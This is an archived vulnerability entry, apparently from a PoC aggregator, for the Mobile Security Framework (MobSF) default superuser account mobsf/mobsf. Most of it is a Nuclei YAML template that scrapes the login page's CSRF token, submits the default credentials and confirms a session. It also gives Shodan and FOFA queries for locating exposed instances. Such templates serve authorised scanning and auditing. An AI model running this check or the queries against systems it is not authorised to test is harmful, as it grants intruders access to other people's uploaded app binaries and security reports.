---
title: 'mobsf-default-login: MobSF - Default Login'
cve: ''
severity: 高危
type: ''
vendor: mobsf
product: mobsf
published: '2026-11-16'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/mobsf/mobsf-default-login.yaml
biupoc_url: https://poc.biu.life/ti/Hd-1s0IQCd9zVl_yGU7djYQMNOVlJUcs23RYtM4aUpAN2mLfS4h4PrVMQgNIqZY_Ox5Wc0kYiC6HlgI
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/mobsf/mobsf-default-login.yaml
---

# mobsf-default-login: MobSF - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Hd-1s0IQCd9zVl_yGU7djYQMNOVlJUcs23RYtM4aUpAN2mLfS4h4PrVMQgNIqZY_Ox5Wc0kYiC6HlgI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：mobsf
- **收录日期**：2026-11-16
- **PoC 状态**：Public

## 描述

Mobile Security Framework (MobSF) 4.0.7 and later creates the superuser mobsf with the password mobsf in the official Docker image and in setup.sh. An attacker who logs in with these credentials can read uploaded mobile application binaries and analysis reports and start new scans.

## PoC

```yaml
id: mobsf-default-login

info:
  name: MobSF - Default Login
  author: s4e-io
  severity: high
  description: |
    Mobile Security Framework (MobSF) 4.0.7 and later creates the superuser mobsf with the password mobsf in the official Docker image and in setup.sh. An attacker who logs in with these credentials can read uploaded mobile application binaries and analysis reports and start new scans.
  reference:
    - https://github.com/MobSF/Mobile-Security-Framework-MobSF/blob/v4.6.4/README.md
    - https://github.com/MobSF/Mobile-Security-Framework-MobSF/blob/v4.6.4/Dockerfile
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    verified: true
    vendor: mobsf
    product: mobsf
    shodan-query: http.html:"Mobile Security Framework - MobSF"
    fofa-query: body="Mobile Security Framework - MobSF"
  tags: mobsf,default-login,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET /login/ HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "Mobile Security Framework - MobSF", "csrfmiddlewaretoken", "name=\"password\"")'
        condition: and
        internal: true

    extractors:
      - type: regex
        name: csrfmiddlewaretoken
        part: body
        group: 1
        regex:
          - 'name="csrfmiddlewaretoken" value="([^"]+)"'
        internal: true

  - raw:
      - |
        POST /login/ HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Referer: {{BaseURL}}/login/

        csrfmiddlewaretoken={{csrfmiddlewaretoken}}&username={{username}}&password={{password}}

    attack: pitchfork
    payloads:
      username:
        - mobsf
      password:
        - mobsf

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 302'
          - 'contains(header, "sessionid=")'
          - 'regex("(?mi)^location:\\s*/\\s*$", header)'
        condition: and

    extractors:
      - type: dsl
        dsl:
          - username + ":" + password
# digest: 490a00463044022029ba0295cd9fae7ffbcb05056a3d04a5ee3978be539143c6b98d8988700022580220523f525b70a67ea335a7a6383c363566fb8c90046750438a81dd923bf4ced8c3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_mobsf-default-login-mobsf-default-login.yaml`](../../pocs/2026/2026_mobsf-default-login-mobsf-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/mobsf/mobsf-default-login.yaml
